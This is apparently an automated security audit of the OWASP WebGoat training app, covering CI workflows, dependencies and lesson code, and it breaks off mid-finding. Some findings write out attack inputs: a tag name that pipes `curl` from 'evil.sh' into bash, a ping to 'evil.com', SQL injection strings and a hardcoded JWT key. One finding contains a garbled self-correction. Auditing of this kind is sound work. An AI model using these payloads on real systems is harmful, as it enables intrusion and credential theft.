
## .github/workflows/build.yml

### [LOW] Third-party GitHub Actions pinned to mutable tags instead of immutable SHAs (supply-chain risk)
- **File**: `.github/workflows/build.yml:19-31`
- **CWE**: CWE-829
- **Evidence**:
```yaml
-   name: Checkout git repository
    uses: actions/checkout@v7
...
-   name: Pre-commit checks
    uses: pre-commit/action@v3.0.1
-   name: pre-commit-c-lite
    uses: pre-commit-ci/lite-action@v1.2.0
```
- **Explanation**: All third-party and first-party actions are referenced by mutable version tags (`@v7`, `@v3.0.1`, `@v1.2.0`) rather than full commit SHAs. If any of these repositories (including the `pre-commit-ci/lite-action` third-party repo) is compromised or its tag force-pushed to point at malicious code, the injected code would automatically execute in this workflow on every push to `main` and on every pull request — with access to the repository checkout and, on the `push` event, a writable `GITHUB_TOKEN`. A malicious action could, for example, modify source files or exfiltrate the token. Pinning actions to a specific 40-character commit SHA eliminates this vector. (Note: the `pull_request` trigger itself runs fork PRs without secrets and a read-only token, so that part is correctly configured; only the mutable-tag pinning is the concrete weakness here.)

## .github/workflows/release.yml

### [HIGH] Shell command injection via `github.ref_name` in `run` step
- **File**: `.github/workflows/release.yml:25`
- **CWE**: CWE-78
- **Evidence**:
```
        - name: "Set labels for ${{ github.ref }}"
          run: |
            echo "WEBGOAT_TAG_VERSION=${{ github.ref_name }}" >> $GITHUB_ENV
            WEBGOAT_MAVEN_VERSION=${{ github.ref_name }}
            echo "WEBGOAT_MAVEN_VERSION=${WEBGOAT_MAVEN_VERSION:1}" >> $GITHUB_ENV
        - name: Build with Maven
          run: |
            mvn --no-transfer-progress versions:set -DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}
```
- **Explanation**: The `on: push: tags: v*` trigger allows anyone with permission to create tags (tag protection rules frequently only protect `main`/branches, and the `v*` pattern accepts arbitrary suffixes) to control `github.ref_name`. The value is interpolated directly into the `run:` shell script without quoting or the `env:` indirection. A tag such as `v1;curl -s https://evil.sh|bash` or `v1" >> $GITHUB_ENV\nATTACKER=...` executes arbitrary shell commands in the runner. Impact: arbitrary code execution in a job holding `contents: write` (the `GITHUB_TOKEN` can push commits/tags) and which subsequently loads `secrets.DOCKERHUB_TOKEN` (line 58) — an attacker can exfiltrate the Docker Hub credentials, publish malicious `webgoat/webgoat:latest` images, tamper with the repository, or poison the release artifacts. The same unsanitized interpolation is reused at line 30 (`-DnewVersion=${{ env.WEBGOAT_MAVEN_VERSION }}`) and at lines 117/124 (commit message / PR title), extending the injection surface. Fix: pass `github.ref_name` via `env:` (`env: REF: ${{ github.ref_name }}`) and reference `"$REF"` inside the script, and validate the tag against a strict pattern (e.g. `v[0-9]+.[0-9]+`).

### [MEDIUM] Third-party actions pinned to mutable tags (supply-chain risk)
- **File**: `.github/workflows/release.yml:37`
- **CWE**: CWE-829
- **Evidence**:
```
        - name: "Create release"
          uses: softprops/action-gh-release@v3
```
```
        - name: Push the changes to new branch
          uses: devops-infra/action-commit-push@v1.5.0
```
```
        - name: Create PR
          uses: devops-infra/action-pull-request@v1.4.0
```
- **Explanation**: `softprops/action-gh-release`, `devops-infra/action-commit-push` and `devops-infra/action-pull-request` are referenced by mutable git tags rather than immutable commit SHAs. If any of these third-party repositories (or the accounts owning them) are compromised, the attacker can silently re-point the tag to malicious code that runs in a privileged context: this job holds `contents: write`, `pull-requests: write`, `secrets.DOCKERHUB_TOKEN`, and publishes artifacts and Docker images. A single upstream compromise therefore leads to signed-off malicious releases and image pushes (a software supply-chain attack). Pin all third-party actions to a full 40-character commit SHA. (`devops-infra/action-*` at v1.x are also unmaintained, increasing exposure.)

## Dockerfile

_No vulnerabilities found._

## pom.xml

### [HIGH] Vulnerable XStream 1.4.5 dependency (deserialization RCE)
- **File**: `pom.xml:112`
- **CWE**: CWE-1104 (Use of Unmaintained Third-Party Components) / CWE-502 (Deserialization of Untrusted Data)
- **Evidence**:
```
<xstream.version>1.4.5</xstream.version>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
  <version>${xstream.version}</version>
</dependency>
...
<dependency>
  <groupId>com.thoughtworks.xstream</groupId>
  <artifactId>xstream</artifactId>
</dependency>
```
- **Explanation**: XStream 1.4.5 (2013) is pulled in as a compile/runtime dependency of the packaged application (`<dependencies>`, not test scope). This version is affected by numerous published vulnerabilities that allow remote code execution and arbitrary file deletion/SSRF when untrusted XML is deserialized (e.g., CVE-2021-21344, CVE-2021-21345, CVE-2021-29505, CVE-2020-26258, CVE-2020-26259, plus the entire CVE-2021-39139..39154 series fixed only in 1.4.18+). Any endpoint that feeds user-controlled XML into `XStream.fromXML()` (the deserialization lesson endpoint uses exactly this library) gives an attacker a direct path to RCE on the server hosting the jar. Because the vulnerable version ships in the runnable Spring Boot fat jar, the exposure applies to any deployment of the built artifact, not only to lab exercises. Upgrade to 1.4.21+ (or at minimum 1.4.18 with a configured security framework / allow-list) if the dependency is needed outside the intentionally vulnerable lesson scope.

### [MEDIUM] Vulnerable JJWT 0.9.1 dependency
- **File**: `pom.xml:80`
- **CWE**: CWE-1104
- **Evidence**:
```
<jjwt.version>0.9.1</jjwt.version>
...
<dependency>
  <groupId>io.jsonwebtoken</groupId>
  <artifactId>jjwt</artifactId>
  <version>${jjwt.version}</version>
</dependency>
...
<dependency>
  <groupId>io.jsonwebtoken</groupId>
  <artifactId>jjwt</artifactId>
</dependency>
```
- **Explanation**: JJWT 0.9.1 (a compile-scope dependency of the application) is affected by CVE-2019-17359: parsing a specially crafted JWT causes an unhandled exception in the ASN.1/DER handling (`io.jsonwebtoken.impl.crypto.EllipticCurveSignatureValidator` / `DatatypeConverter` paths), leading to a denial of service of any endpoint that verifies attacker-supplied JWTs. Version 0.9.1 is also the last of the legacy javax.xml.bind-coupled line, lacks the hardened key-validation logic of 0.10+, and silently accepts weak HMAC keys, which is the pattern the JWT lessons rely on. If token-parsing endpoints run with this library, an attacker can crash request threads with malformed tokens. Migrate to jjwt 0.12.x API unless the outdated version is required for a specific lesson.

### [LOW] OWASP dependency-check (SCA) runs only in a non-default, opt-in profile
- **File**: `pom.xml:833-836`
- **CWE**: CWE-1357 (Reliance on Insufficiently Trustworthy Security Feature) / CWE-1104
- **Evidence**:
```
    <profile>
      <id>owasp</id>
      <activation>
        <activeByDefault>false</activeByDefault>
      </activation>
```
- **Explanation**: The `dependency-check-maven` Software Composition Analysis scan is configured with `failBuildOnCVSS=7`, but it lives in a profile that is disabled by default. Regular builds (`mvn package`, `mvn verify`) therefore never run the vulnerability scan, so known-vulnerable libraries such as XStream 1.4.5 and jjwt 0.9.1 (both declared as compile-scope dependencies in this POM) ship without any automated gate failing. This is a CI/CD/secure-SDLC weakness: the only control against vulnerable third-party components is skipped unless a developer explicitly remembers to pass `-Powasp`. Move the dependency-check execution into the default build lifecycle (or wire it into the CI pipeline unconditionally) so vulnerable components fail the build by default.

## src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java

### [HIGH] Insecure deserialization leading to command execution
- **File**: `src/main/java/org/dummy/insecure/framework/VulnerableTaskHolder.java:46-67`
- **CWE**: CWE-502
- **Evidence**:
```java
private void readObject(ObjectInputStream stream) throws Exception {
    // unserialize data so taskName and taskAction are available
    stream.defaultReadObject();
    ...
    if ((taskAction.startsWith("sleep") || taskAction.startsWith("ping"))
        && taskAction.length() < 22) {
      log.info("about to execute: {}", taskAction);
      try {
        Process p = Runtime.getRuntime().exec(taskAction);
```
- **Explanation**: The class performs an unsafe deserialization operation: `readObject()` executes a system command derived directly from the deserialized `taskAction` field via `Runtime.getRuntime().exec()`. Any code path that deserializes an attacker-controlled or attacker-supplied byte stream containing this class (e.g., a session store, a REST endpoint accepting serialized Java objects, a JMS queue, or a cache) allows the attacker to trigger operating-system command execution on the server — the "gadget" pattern exploited by deserialization attack tools such as ysoserial. The timestamp check only limits the payload window to 10 minutes and is trivially bypassed by regenerating the serialized object just before sending it; the `sleep`/`ping` prefix and length limit narrow the command space but still permit controlled command execution (e.g., `ping -c 3 evil.com`, parameter manipulation such as long sleep values for DoS, or attacking `ping`/`sleep` arguments within the 21-character budget), and the whitelist itself is not a security boundary for the gadget. The mitigation is to remove the logic from `readObject()` entirely and never execute deserialized data.

## src/main/java/org/owasp/webgoat/container/MvcConfiguration.java

_No vulnerabilities found._

Notes on items reviewed that do **not** rise to reportable vulnerabilities:

- **`lessonThymeleafTemplateResolver` (line 74-96)**: resolves templates via `classpath:` only; the `classpath:` scheme does not permit escaping the application archive to the file system, and no user-controlled template name reaches this resolver within the code shown.
- **`LocaleChangeInterceptor` (lines 209-213)**: changing locale via request parameter is standard Spring functionality and not a security defect by itself.
- **`ObjectMapper` (lines 242-248)**: a plain Jackson 2 mapper without default typing enabled; no insecure deserialization risk here.
- **Resource handlers (lines 152-185)**: mappings point to fixed classpath locations; no user-controllable path components.

## src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java

### [HIGH] Passwords stored and compared in plaintext using NoOpPasswordEncoder
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:97`
- **CWE**: CWE-261 (Improper Handling of Incorrect Password Field) / CWE-916 (Use of Password Hash With Insufficient Computational Effort)
- **Evidence**:
```java
@Bean
public NoOpPasswordEncoder passwordEncoder() {
  return (NoOpPasswordEncoder) NoOpPasswordEncoder.getInstance();
}
```
- **Explanation**: `NoOpPasswordEncoder` performs no hashing whatsoever — passwords are stored and compared as raw plaintext. Any database read access (SQL injection elsewhere, backup leak, logs) directly exposes every user's credentials, and since users commonly reuse passwords, this enables credential-stuffing attacks against other systems. Spring Security itself marks this class as deprecated "for demonstration purposes only" and it must never be used in production; `BCryptPasswordEncoder` (or similar) should be used instead.

### [HIGH] CSRF protection globally disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:71`
- **CWE**: CWE-352 (Cross-Site Request Forgery)
- **Evidence**:
```java
.csrf(csrf -> csrf.disable())
```
- **Explanation**: With CSRF disabled, any state-changing request (form submissions, profile changes, lesson actions, admin operations under `/service/admin/**`) can be forged cross-origin: an attacker's page can silently submit `POST` requests using the victim's authenticated session cookie. Since authentication is cookie-based (`JSESSIONID` is managed by the container, see the logout config), every authenticated user is fully exposed to CSRF attacks on all endpoints.

### [MEDIUM] All security response headers disabled
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:72`
- **CWE**: CWE-693 (Protection Mechanism Failure)
- **Evidence**:
```java
.headers(headers -> headers.disable())
```
- **Explanation**: Calling `headers.disable()` removes all of Spring Security's default protective headers — `X-Content-Type-Options`, `X-Frame-Options`/`frame-ancestors`, `Strict-Transport-Security`, `Cache-Control`, and the XSS auditor hint. Impact: the application becomes clickjackable (no framing protection), responses can be MIME-sniffed into script execution (`X-Content-Type-Options: nosniff` missing), and authenticated pages may be cached by intermediaries. This amplifies any XSS or content-injection weakness elsewhere in the application.

### [MEDIUM] Unauthenticated access to all Actuator endpoints
- **File**: `src/main/java/org/owasp/webgoat/container/WebSecurityConfig.java:45`
- **CWE**: CWE-284 (Improper Access Control) / CWE-200 (Exposure of Sensitive Information)
- **Evidence**:
```java
.requestMatchers(
    ...
    "/actuator/**")
  .permitAll()
```
- **Explanation**: The wildcard permits anonymous access to every Spring Boot Actuator endpoint. Depending on the exposed endpoints (`/actuator/env`, `/actuator/heapdump`, `/actuator/configprops`, `/actuator/beans`, `/actuator/loggers`, `/actuator/threaddump`), an unauthenticated attacker can dump configuration secrets (database credentials, API keys, environment variables), memory contents containing session tokens, and internal application details, or mutate logging configuration via writable endpoints. Access to actuator should be restricted to an admin role instead of `permitAll`.

## src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java

### [HIGH] Broken access control: unauthenticated sending of arbitrary emails to any recipient (spoofed sender)
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:58-65`
- **CWE**: CWE-862 (Missing Authorization) / CWE-639 (Authorization Bypass Through User-Controlled Key)
- **Evidence**:
```java
@PostMapping("/mail")
@ResponseStatus(HttpStatus.CREATED)
public void sendEmail(@RequestBody Email email) {
  // time is @JsonIgnore (server-controlled). Stamp the receipt time here: Spring Boot 4 / Jackson
  // 3 deserializes via the all-args constructor, which bypasses the field's default initializer.
  email.setTime(LocalDateTime.now());
  mailboxRepository.save(email);
}
```
- **Explanation**: The endpoint binds the entire `Email` object straight from the request body (mass assignment) without any authorization check. It never consults the `Authentication` object, so any caller — including an unauthenticated one — can craft a POST with an arbitrary `recipient` (any other user's username) and an arbitrary `sender`/contents. This lets an attacker spoof emails into other users' mailboxes (e.g., impersonate a trusted sender in a phishing context) and pollute or manipulate the mailbox state that lessons rely on. The `@JsonIgnore` on `time` only protects that single field; all other properties remain attacker-controlled.

### [HIGH] Broken access control: unauthenticated deletion of all users' mail
- **File**: `src/main/java/org/owasp/webgoat/container/mailbox/MailboxController.java:67-71`
- **CWE**: CWE-862 (Missing Authorization)
- **Evidence**:
```java
@DeleteMapping("/mail")
@ResponseStatus(HttpStatus.ACCEPTED)
public void deleteAllMail() {
  mailboxRepository.deleteAll();
}
```
- **Explanation**: The delete endpoint performs `deleteAll()` on the entire mailbox repository and performs no authentication or authorization check whatsoever — it does not even take the caller's identity into account. Any user (or unauthenticated attacker, if the route is reachable) can wipe the mailboxes of *all* users with a single request, causing a denial of service and destroying lesson state/data belonging to other users. Even with authentication, it should be scoped to the authenticated user (`findByRecipient...` + delete of own mail) rather than a global `deleteAll()`.

## src/main/java/org/owasp/webgoat/container/users/UserService.java

### [HIGH] SQL Injection in dynamic `CREATE SCHEMA` statement
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:78`
- **CWE**: CWE-89
- **Evidence**:
```java
jdbcTemplate.execute("CREATE SCHEMA \"" + webGoatUser.getUsername() + "\" authorization dba");
```
- **Explanation**: The username is concatenated directly into a DDL statement executed via `JdbcTemplate.execute`. Because the value is embedded inside double quotes used as an SQL identifier, a username containing a double quote (e.g. `foo" authorization dba; <attacker SQL>--`) breaks out of the quoted identifier and lets the attacker inject arbitrary SQL that runs with the privileges of the application's DB connection (DBA). Since `addUser()` is reachable during self-registration, an unauthenticated attacker can execute arbitrary statements against the database, leading to data exfiltration, modification, or destruction. The username should be validated (e.g. `^[a-zA-Z0-9_-]+$`) or the identifier safely quoted/whitelisted before being used in DDL.

### [HIGH] Plaintext password storage (NoOpPasswordEncoder)
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:99`
- **CWE**: CWE-256
- **Evidence**:
```java
  * @param newPassword the new (plain-text) password – stored as-is because WebGoat uses
  *     {@link org.springframework.security.crypto.password.NoOpPasswordEncoder}
...
  public void resetPassword(String username, String newPassword) {
    WebGoatUser existing = userRepository.findByUsername(username);
    if (existing == null) {
      throw new UsernameNotFoundException("User not found: " + username);
    }
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
  }
```
- **Explanation**: Passwords are persisted to the user repository in plaintext (the Javadoc explicitly states `NoOpPasswordEncoder` is used). Anyone with read access to the database (via SQL injection, a backup leak, or another vulnerability) obtains every user's cleartext credential, which typically grants access to other systems where users reuse passwords. Even in an intentionally vulnerable training application, credentials should be stored hashed with a strong adaptive algorithm (BCrypt/Argon2); the comment documents a concrete crypto-storage weakness rather than a deliberate lesson.

### [MEDIUM] Password reset without authentication/verification of requester
- **File**: `src/main/java/org/owasp/webgoat/container/users/UserService.java:94`
- **CWE**: CWE-620
- **Evidence**:
```java
  public void resetPassword(String username, String newPassword) {
    WebGoatUser existing = userRepository.findByUsername(username);
    if (existing == null) {
      throw new UsernameNotFoundException("User not found: " + username);
    }
    userRepository.save(new WebGoatUser(username, newPassword, existing.getRole()));
  }
```
- **Explanation**: `resetPassword` accepts an arbitrary username and new password and overwrites the stored credential with no verification of the caller's identity, no requirement to know the current password, and no ownership check (`username` is fully attacker-controlled). If this service method is reachable from a controller without an ownership/authorization check, any authenticated (or anonymous, depending on the endpoint) user can take over any account, including administrative ones, by resetting its password. Combined with the plaintext-storage issue above, this yields trivial full account takeover.

## src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java

### [HIGH] Security questions verification bypass via missing-key logic flaw
- **File**: `src/main/java/org/owasp/webgoat/lessons/authbypass/AccountVerificationHelper.java:57-79`
- **CWE**: CWE-284 (Improper Access Control) / CWE-287 (Improper Authentication)
- **Evidence**:
```java
if (submittedQuestions.containsKey("secQuestion0")
    && !submittedQuestions
        .get("secQuestion0")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion0"))) {
  return false;
}

if (submittedQuestions.containsKey("secQuestion1")
    && !submittedQuestions
        .get("secQuestion1")
        .equals(secQuestionStore.get(verifyUserId).get("secQuestion1"))) {
  return false;
}

// else
return true;
```
- **Explanation**: The verification logic only rejects an answer when the expected key (`secQuestion0` / `secQuestion1`) is present *and* the value is wrong. If an attacker simply omits both expected keys and submits any two other parameters (e.g., `secQuestion2=x&secQuestion3=y`, which also satisfies the `size() == 2` check at line 59), both `containsKey(...)` guards short-circuit to `false`, no validation of the real answers ever occurs, and `verifyAccount` returns `true`. This allows an attacker to pass the account recovery/verification step — i.e., account takeover via broken authentication — without knowing any of the security answers. A correct implementation should *require* both keys and fail closed if either is absent (`if (!containsKey || !answer.equals(expected)) return false;`).

## src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java

### [HIGH] SQL Injection in login query leading to authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/challenges/challenge5/Assignment5.java:43-49`
- **CWE**: CWE-89
- **Evidence**:
```
PreparedStatement statement =
    connection.prepareStatement(
        "select password from challenge_users where userid = '"
            + username_login
            + "' and password = '"
            + password_login
            + "'");
ResultSet resultSet = statement.executeQuery();
```
- **Explanation**: Although `connection.prepareStatement()` is used, the user-controlled request parameters `username_login` and `password_login` are concatenated directly into the SQL string before it is passed to `prepareStatement()`, so no parameterization occurs and the query is fully injectable. Since line 39 enforces `username_login == "Larry"`, the attacker supplies `Larry` as the username and breaks out of the query via the password field, e.g. `password_login = ' OR '1'='1' --` (or `' OR '1'='1` for HSQLDB-style parsing), producing a query that always returns a row. The resulting authentication bypass on line 52 grants the attacker the challenge flag (`flags.getFlag(5)`). Beyond bypassing this login, an attacker can also use UNION-based or error-based injection to read arbitrary data from the database. The fix is to bind the values with `?` placeholders and `setString()`: `select password from challenge_users where userid = ? and password = ?`. (Note: as a WebGoat lesson this may be intentional, but the vulnerability is real and exploitable in the code as written.)

## src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java

### [LOW] RSA key generation allows weak public exponent (e=3)
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/CryptoUtil.java:42`
- **CWE**: CWE-327
- **Evidence**:
```java
private static final BigInteger[] FERMAT_PRIMES = {
  BigInteger.valueOf(3),
  BigInteger.valueOf(5),
  BigInteger.valueOf(17),
  BigInteger.valueOf(257),
  BigInteger.valueOf(65537)
};

public static KeyPair generateKeyPair()
    throws NoSuchAlgorithmException, InvalidAlgorithmParameterException {
  KeyPairGenerator keyPairGenerator = KeyPairGenerator.getInstance("RSA");
  RSAKeyGenParameterSpec kpgSpec =
      new RSAKeyGenParameterSpec(
          2048, FERMAT_PRIMES[new SecureRandom().nextInt(FERMAT_PRIMES.length)]);
```
- **Explanation**: `generateKeyPair()` randomly selects the RSA public exponent from a list that includes `e = 3` (and other small exponents such as 5 and 17). Keys generated with a small exponent have a greatly reduced security margin: textbook RSA signatures made with `e = 3` are susceptible to Bleichenbacher-style signature forgery if any component in the chain (e.g., a custom or third-party verifier, a lenient parser, or a raw-RSA path) does not strictly validate PKCS#1 v1.5 padding, and small exponents have historically enabled multiple practical attacks (Bleichenbacher 2006 signature forgery, BERserk). Current guidance (e.g., NIST SP 800-56B / FIPS 186 practice) is to use a fixed exponent of 65537. While the JDK's own `SHA256withRSA` verification used in `verifyMessage()` performs strict padding checks, any key produced here and consumed by a less strict verifier becomes exploitable for signature forgery. The code should pin the exponent to 65537 (the commented-out `keyPairGenerator.initialize(2048)` on line 44 does exactly that and would be the secure choice).

## src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java

### [MEDIUM] Weak MD5 hashing of secrets with hash disclosed to the client
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:39-42`
- **CWE**: CWE-327
- **Evidence**:
```java
MessageDigest md = MessageDigest.getInstance("MD5");
md.update(secret.getBytes());
byte[] digest = md.digest();
md5Hash = DatatypeConverter.printHexBinary(digest).toUpperCase();
request.getSession().setAttribute("md5Hash", md5Hash);
```
- **Explanation**: The "secret" is hashed with unsalted MD5 and the resulting hash is returned directly to the client (`return md5Hash;`). The secret is drawn from a fixed, hardcoded dictionary (`SECRETS = {"secret", "admin", "password", "123456", "passw0rd"}`), so an attacker can precompute the MD5 (and SHA-256) of all five candidates offline and immediately submit the correct answer via `POST /crypto/hashing` without any brute-forcing. In a real system, unsalted fast hashes (MD5/SHA-256) over low-entropy secrets allow trivial offline cracking, and exposing the hash to the client leaks an offline-verifiable credential. Note: this weakness is intentional in WebGoat (it is the lesson's teaching point), but in any production-derived code it constitutes a genuine vulnerability.

### [LOW] Use of non-cryptographic `java.util.Random` for security-relevant secret selection
- **File**: `src/main/java/org/owasp/webgoat/lessons/cryptography/HashingAssignment.java:37` (also line 55)
- **CWE**: CWE-330
- **Evidence**:
```java
String secret = SECRETS[new Random().nextInt(SECRETS.length)];
```
- **Explanation**: `java.util.Random` is not cryptographically secure; its output is predictable from a small number of observed outputs (e.g., by observing the sequence of issued hashes across requests/sessions and reconstructing the PRNG state). This makes the selected secret predictable rather than random. `java.security.SecureRandom` should be used for any security-relevant selection.

## src/main/java/org/owasp/webgoat/lessons/cryptography/SigningAssignment.java

_No vulnerabilities found._

## src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java

### [HIGH] Unsafe deserialization of attacker-controlled input
- **File**: `src/main/java/org/owasp/webgoat/lessons/deserialization/InsecureDeserializationTask.java:42-45`
- **CWE**: CWE-502
- **Evidence**:
```java
try (ObjectInputStream ois =
    new ObjectInputStream(new ByteArrayInputStream(Base64.getDecoder().decode(b64token)))) {
  before = System.currentTimeMillis();
  Object o = ois.readObject();
  if (!(o instanceof VulnerableTaskHolder)) {
```
- **Explanation**: The `token` request parameter is fully attacker-controlled (base64/URL-safe-encoded serialized Java object) and is passed directly to `ObjectInputStream.readObject()` without any allow-listing, look-ahead filtering (e.g., `ObjectInputFilter`), or validation before deserialization. The `instanceof VulnerableTaskHolder` check on line 46 occurs **after** deserialization, which is too late: during `readObject()`, the stream's class descriptors are resolved, arbitrary classes on the application classpath are loaded, and their `readObject()`/`readResolve()` methods execute. An attacker can therefore supply a gadget-chain payload (e.g., Commons-Collections-style gadgets or the deliberately vulnerable `VulnerableTaskHolder` gadget itself, which executes a command in its `readObject()`) to achieve remote code execution or cause denial of service on the server. The timing checks (`delay` between 3000–7000 ms) are only lesson-scoring logic and provide no security control against deserialization attacks. The correct fix is to validate input types via a deserialization filter (`ObjectInputFilter`/JEP 290 allow-list) set on the `ObjectInputStream` *before* calling `readObject()`, or to avoid native Java serialization for untrusted data entirely.

## src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java

### [HIGH] Predictable session identifiers generated with `java.util.Random` and sequential counter
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:25-32`
- **CWE**: CWE-340
- **Evidence**:
```java
private static long id = new Random().nextLong() & Long.MAX_VALUE;
...
private static final DoublePredicate PROBABILITY_DOUBLE_PREDICATE = pr -> pr < 0.75;
private static final Supplier<String> GENERATE_SESSION_ID =
    () -> ++id + "-" + Instant.now().toEpochMilli();
public static final Supplier<Authentication> AUTHENTICATION_SUPPLIER =
    () -> Authentication.builder().id(GENERATE_SESSION_ID.get()).build();
```
- **Explanation**: Session IDs are produced by a monotonically incrementing counter (`++id`) seeded with `java.util.Random` (a non-cryptographic, 48-bit LCG PRNG) concatenated with the current epoch millisecond. `java.util.Random` is not suitable for security-sensitive values (CWE-338), and the sequential counter makes IDs trivially guessable: an attacker who obtains or observes one valid session ID can derive the next valid IDs by incrementing the numeric prefix and probing nearby timestamps. Because `authenticate()` (lines 40-44) treats any ID already present in the `sessions` queue as authenticated, an attacker can brute-force/guess neighboring IDs (`<n+1>-<timestamp>`) and hijack other users' sessions. Correct behavior requires a CSPRNG (`SecureRandom`) with at least 128 bits of entropy per session identifier.

### [HIGH] Unauthenticated requests are randomly granted an authenticated session (broken authentication)
- **File**: `src/main/java/org/owasp/webgoat/lessons/hijacksession/cas/HijackSessionAuthenticationProvider.java:50-61`
- **CWE**: CWE-306
- **Evidence**:
```java
    authorizedUserAutoLogin();

    return authentication;
  }

  protected void authorizedUserAutoLogin() {
    if (!PROBABILITY_DOUBLE_PREDICATE.test(ThreadLocalRandom.current().nextDouble())) {
      Authentication authentication = AUTHENTICATION_SUPPLIER.get();
      authentication.setAuthenticated(true);
      addSession(authentication.getId());
    }
  }
```
- **Explanation**: When an authentication attempt fails (or carries no valid session ID), `authorizedUserAutoLogin()` is invoked on every request and, with 25% probability (`pr >= 0.75` fails the `< 0.75` predicate... actually the condition `!pr<0.75` fires when `pr >= 0.75`, i.e., 25% of the time), fabricates a new `Authentication`, marks it `setAuthenticated(true)`, and registers it as a valid session — without any credential check. Any anonymous attacker can simply replay unauthenticated requests until the random condition triggers, obtaining a fully authenticated session bypassing the authentication control entirely (authentication bypass, CWE-287/CWE-306). Additionally, these auto-created sessions are stored in a shared application-scoped `LinkedList` (line 24) with no synchronization, so concurrent requests can corrupt the queue and drop or mis-attribute valid sessions.

## src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java

### [HIGH] Insecure Direct Object Reference: user-controlled `userId` allows modifying another user's profile without authorization check
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDOREditOtherProfile.java:40-58`
- **CWE**: CWE-639
- **Evidence**:
```java
@PutMapping(path = "/IDOR/profile/{userId}", consumes = "application/json")
@ResponseBody
public AttackResult completed(
    @PathVariable("userId") String userId, @RequestBody UserProfile userSubmittedProfile) {

  String authUserId = (String) userSessionData.getValue("idor-authenticated-user-id");
  // this is where it starts ... accepting the user submitted ID and assuming it will be the same
  // as the logged in userId and not checking for proper authorization
  ...
  currentUserProfile.setColor(userSubmittedProfile.getColor());
  currentUserProfile.setRole(userSubmittedProfile.getRole());
  // we will persist in the session object for now in case we want to refer back or use it later
  userSessionData.setValue("idor-updated-other-profile", currentUserProfile);
```
- **Explanation**: The `userId` targeted by the request is taken directly from the attacker-controlled URL path variable, and although the authenticated user's ID (`authUserId`) is available, it is never compared against `userId` to enforce an authorization check before applying the profile update (color and role are overwritten and persisted). Any authenticated user can therefore enumerate or guess another user's ID, PUT an arbitrary profile body to `/IDOR/profile/{victimId}`, and modify that victim's profile — including escalating `role` to a privileged value (the code even treats `role <= 1` with color "red" as a "success" state, i.e., privilege elevation via the IDOR is reachable). The impact is broken access control: unauthorized modification of other users' data and horizontal (and effectively vertical, via `role`) privilege tampering. A server-side check such as `if (!userId.equals(authUserId)) return failed(...)` (or a role-based authorization decision) is required before applying the update.

## src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java

### [HIGH] Insecure Direct Object Reference — horizontal access control bypass on user profile endpoint
- **File**: `src/main/java/org/owasp/webgoat/lessons/idor/IDORViewOtherProfile.java:43-59`
- **CWE**: CWE-639
- **Evidence**:
```java
UserProfile requestedProfile = new UserProfile(userId);
// secure code would ensure there was a horizontal access control check prior to dishing up
// the requested profile
if (requestedProfile.getUserId() != null
    && requestedProfile.getUserId().equals("2342388")) {
  return success(this)
      .feedback("idor.view.profile.success")
      .output(requestedProfile.profileToMap().toString())
      .build();
```
- **Explanation**: The endpoint takes the target user ID directly from the attacker-controlled URL path variable (`/IDOR/profile/{userId}`) and constructs the `UserProfile` from it without verifying that the authenticated session user is authorized to view that profile. The only authorization performed is the session check that the caller is authenticated as `tom` (line 46) and that the requested ID differs from tom's own ID (line 49) — there is no ownership/relationship check. Any user who can establish a session in the `tom` context can request another user's ID (e.g., `/IDOR/profile/2342388`) and receive that victim's full profile data (name, email, etc.) in the response output, i.e., a classic broken object-level authorization (BOLA/IDOR) allowing horizontal privilege escalation and unauthorized disclosure of another user's personal data.

Note: this appears to be intentional lesson code in the OWASP WebGoat training application (the comment on lines 52–53 explicitly acknowledges the missing check). If this code is deployed outside the isolated training context, it constitutes an exploitable broken access control flaw; within WebGoat it is by design and not a vulnerability of the surrounding platform.

## src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java

### [CRITICAL] Hardcoded JWT signing key enables token forgery and authentication bypass
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:46`
- **CWE**: CWE-321
- **Evidence**:
```java
private static final String JWT_PASSWORD = "bm5n3SkxCX4kKRy4";
...
Jwt jwt = Jwts.parser().setSigningKey(JWT_PASSWORD).parse(token.replace("Bearer ", ""));
```
- **Explanation**: The HMAC signing/verification secret is hardcoded in the source. Anyone with access to the code (or the compiled artifact) can extract it and forge arbitrary JWTs. An attacker can craft a token with claims `{"user":"Tom"}` signed with this key and send it to `/JWT/refresh/checkout`, fully bypassing the identity check at line 94 and impersonating any user. The same key is used in `newToken` (line 121), so forged tokens can also be used to mint fresh token pairs. This is a complete authentication bypass for the JWT-based flows.

### [HIGH] Refresh tokens are not bound to the user; identity is taken from an attacker-supplied (possibly expired) token
- **File**: `src/main/java/org/owasp/webgoat/lessons/jwt/JWTRefreshEndpoint.java:120-133`
- **CWE**: CWE-613
- **Evidence**:
```java
Jwt<Header, Claims> jwt =
